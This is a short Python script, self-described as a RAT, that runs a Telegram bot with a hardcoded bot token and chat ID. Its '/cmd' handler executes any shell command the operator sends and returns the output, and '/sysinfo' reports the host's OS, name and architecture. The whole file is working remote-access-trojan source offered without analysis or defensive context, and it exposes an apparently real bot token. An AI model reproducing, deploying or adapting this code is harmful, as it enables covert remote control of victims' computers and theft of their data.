import telebot
import subprocess
import platform
import os

BOT_TOKEN = '9254713009:AAF19L9ulQeIc5d2Qluf7hwxPOWFarlkirk'
CHAT_ID = 8546931997

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start'])
def start(message):
    if message.chat.id == CHAT_ID:
        bot.send_message(message.chat.id, "RAT online. System connected.")

@bot.message_handler(commands=['cmd'])
def cmd(message):
    if message.chat.id == CHAT_ID:
        command = message.text.replace('/cmd ', '')
        try:
            result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, text=True)
            bot.send_message(message.chat.id, f"```\n{result}\n```", parse_mode='Markdown')
        except Exception as e:
            bot.send_message(message.chat.id, f"Error: {e}")

@bot.message_handler(commands=['sysinfo'])
def sysinfo(message):
    if message.chat.id == CHAT_ID:
        info = f"OS: {platform.system()} {platform.release()}\n"
        info += f"User: {platform.node()}\n"
        info += f"Arch: {platform.machine()}"
        bot.send_message(message.chat.id, info)

bot.polling(none_stop=True)
